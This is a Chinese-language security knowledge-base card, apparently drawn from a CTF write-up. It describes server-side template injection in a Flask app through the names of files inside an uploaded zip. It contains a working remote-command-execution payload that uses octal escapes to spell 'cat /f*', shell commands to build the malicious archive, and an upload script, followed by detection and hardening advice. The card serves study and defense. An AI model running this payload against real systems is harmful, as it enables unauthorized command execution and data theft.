---
id: web-python-ssti-zip-filename-render-template-string-octal-escape
title: ZIP 上传文件名注入 Jinja SSTI：解压文件名拼入 render_template_string 渲染，八进制字面量拼出 cat /f* 绕过文件名不能含斜杠
type: scenario
domain: web
path: web/python/ssti
technique: zip-filename-jinja-ssti-octal-escape
tags:
- python
- flask
- jinja2
- ssti
- zip
- file-upload
- filename
- octal-escape
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1176
  verified_at: '2026-12-13T17:49:45+08:00'
  notes: 已对照原文全文与5张截图核对：zip 条目文件名进入 render_template_string 渲染、八进制字面量拼出 cat 加空格加斜杠加 f 星号绕过文件名不能含斜杠、touch 与 zip 的 shell 转义、上传脚本与回显 flag 截图均一致；未在本机复跑
url: /docs/web/python/ssti/web-python-ssti-zip-filename-render-template-string-octal-escape/
draft: false
kb_aliases:
- 文件名 SSTI
- zip 解压文件名模板注入
- render_template_string 文件名
- 八进制绕过文件名斜杠
- cat \40\57\146\52
- Jinja 文件名注入
---

## 一句话结论

Flask 应用接收 zip 上传后 `extractall` 解压，再遍历解压目录把每个**文件名**拼进 `<a href="/cat?file={relative_path}">{file}</a>` 并用 `render_template_string` 渲染整个列表时，文件名即 Jinja 模板源码：构造文件名 `{{config.__init__.__globals__['__builtins__']['eval']("__import__('os').popen('cat'+'\40'+'\57'+'\146'+'\52').read()")}}` 上传即可执行命令。Linux 文件名不能含 `/` 的限制可用 Python 八进制字面量绕过——`'\40'` 是空格、`'\57'` 是 `/`、`'\146'` 是 `f`、`'\52'` 是 `*`，拼接后就是 `cat /f*`。

## 原理

- **sink：文件名进入模板渲染**：代码 `link = f'<a href="/cat?file={relative_path}">{file}</a>'` 把 zip 内文件名原样格式化进 HTML 字符串，随后 `render_template_string('<br>'.join(files_list))` 把整段字符串当 Jinja 模板解析。文件名不是作为数据被转义，而是作为模板源码参与编译，因此其中的 `{{...}}` 表达式会被求值——典型的二阶/文件名 SSTI。
- **文件名可控来源**：zip 条目的文件名由攻击者打包时决定，`ZipFile.extractall` 会按条目名落盘，`os.walk` 再把它读回并拼进模板；即便应用对"文件内容"做了检查，文件名这条通道不受影响。
- **为什么需要八进制**：Linux 文件名不能包含 `/`（目录分隔符），payload 中若直接写 `cat /flag` 无法创建出对应文件；解决办法是把 `/` 等字符放进 Python 字符串字面量的八进制转义里——Jinja 求值 `{{...}}` 时执行的是 Python 表达式，`'cat'+'\40'+'\57'+'\146'+'\52'` 在 Python 中解码为 `cat /f*`，而文件名本身只含反斜杠、数字与字母，不含 `/`。
- **shell 创建文件时的转义**：文件名中的 `{` `}` `[` `]` `(` `)` `'` `"` `+` 等对 shell 有特殊含义（花括号展开、通配、子 shell、引号），`touch`/`zip` 时需用反斜杠逐个转义（如 `\{\{config\.__init__...`），保证落盘文件名与 payload 完全一致；payload 中的空格可用 `\40` 代替，`+` 也可用转义写法。
- **利用表达式**：`config.__init__.__globals__['__builtins__']['eval']("__import__('os').popen(...).read()")` 从 Flask `config` 对象沿 `__init__`（函数）→`__globals__`（模块命名空间）→`__builtins__` 取到内建 `eval`，执行 `os.popen` 并回显命令输出；返回内容出现在上传响应渲染出的文件链接列表中。
- **前提**：上传的 zip 能成功解压、目录可写；应用未对文件名做白名单/清洗（或清洗后可被构造绕过）；`render_template_string` 未启用沙箱且 Jinja 环境未限制 `__` 属性访问。

## 触发条件

- 存在 zip（或其它压缩包）上传接口，解压后遍历文件并把文件名/路径拼进模板字符串渲染。
- 使用 `render_template_string`/`Environment.from_string` 对包含用户可控数据（尤其是文件名）的字符串做渲染，未使用沙箱。
- 目标为 Linux（文件名不能含 `/`，需八进制或其它方式构造命令），Python 字符串八进制转义可用。
- 攻击者能控制压缩包内条目名称，并可观察到渲染结果（回显或 OOB）。

## 利用步骤

1. 构造 Jinja payload，把命令中的 `/`、空格等替换为八进制字面量：`__import__('os').popen('cat'+'\40'+'\57'+'\146'+'\52').read()`（即 `cat /f*`）。
2. 生成文件名并做 shell 转义：对 `{}[]()'" +` 等前置反斜杠，用 `touch \{\{config\.__init__\.__globals__\[\'__builtins__\'\]\[\'eval\'\]\(\"__import__\(\'os\'\)\.popen\(\'cat\'\+\'\\40\'+\'\\57\'+\'\\146\'+\'\\52\'\)\.read\(\)\"\)\}\}` 落盘。
3. 将文件打包为 zip（条目名即上述文件名），通过上传接口提交。
4. 服务端解压后遍历文件名并 `render_template_string`，payload 被求值，命令输出随文件链接列表回显（原文拿到 flag）。
5. 若无回显，改用写文件、外带 DNS/HTTP，或把 `eval` 换成读文件表达式；根据 blacklist 调整八进制/转义写法。

## PoC

文件名（落盘前需按 shell 规则转义）：

```text
{{config.__init__.__globals__['__builtins__']['eval']("__import__('os').popen('cat'+'\40'+'\57'+'\146'+'\52').read()")}}
```

创建与打包（bash）：

```bash
touch \{\{config\.__init__\.__globals__\[\'__builtins__\'\]\[\'eval\'\]\(\"__import__\(\'os\'\)\.popen\(\'cat\'\+\'\\40\'+\'\\57\'+\'\\146\'+\'\\52\'\)\.read\(\)\"\)\}\}
zip 4.zip \{\{config\.__init__\.__globals__\[\'__builtins__\'\]\[\'eval\'\]\(\"__import__\(\'os\'\)\.popen\(\'cat\'\+\'\\40\'+\'\\57\'+\'\\146\'+\'\\52\'\)\.read\(\)\"\)\}\}
```

上传：

```python
import requests
with open('4.zip', 'rb') as f:
    print(requests.post('http://target/', files={'tp_file': f}).text)
```

说明：按原文与截图整理（响应中渲染出链接并回显命令结果），未在本机复跑；八进制转义与 shell 转义需按目标 shell 与文件名处理逻辑调整。

## 变体与关联

- **Jinja SSTI 通用链**：`config.__init__.__globals__.__builtins__` 取 eval 的写法与更多绕过见 [[web-python-ssti-jinja2-letter-blacklist-octal-escape-subscript]]（字母黑名单用八进制/下标绕过）、[[web-python-ssti-jinja2-strict-blacklist-getitem-before-request-memshell]]。
- **文件名/用户数据二渲染**：把用户可控字符串当模板渲染的其它案例见 [[web-generic-ssti-sqli-union-value-jinja-second-render-file-read]]（SQL 结果二次渲染）；本卡的来源是压缩包条目名。
- **zip 上传相关**：`extractall` 路径穿越/zip slip 见 [[web-generic-file-upload-upload-unzip-double-traversal-any-extension]]；本卡不依赖路径穿越，只利用文件名作为模板源码。
- **边界**：文件名清洗（basename、拒绝 `{}`/`{{`/控制字符、重命名）即可阻断；`render_template_string` 改为静态模板 + 上下文变量渲染也可阻断；Jinja 沙箱可限制 `__` 访问，但需核对沙箱绕过面。

## 检测与防御

- 不对用户可控字符串（包括文件名、路径、SQL 结果）调用 `render_template_string`/`from_string`；需要展示文件名时用 `render_template` + 转义后的变量，或在 Jinja 层面用 `|e` 并禁止把数据拼进模板源码。
- 上传处理：对 zip 条目名做 basename、白名单字符、长度限制，拒绝 `{`/`}`/`[`/`]`/`__`/控制字符；解压目录与 Web 分离。
- 检测：上传响应/日志中出现 `{{`、`config.__init__`、`__globals__`、`__builtins__`、`popen` 等模板注入特征；zip 条目名含模板语法；异常命令执行与 `/flag`、`/f*` 访问。
- 加固：Jinja 沙箱（SandboxedEnvironment）限制属性与函数访问，禁用 `eval`/`popen`；上传目录只读挂载或禁止执行。
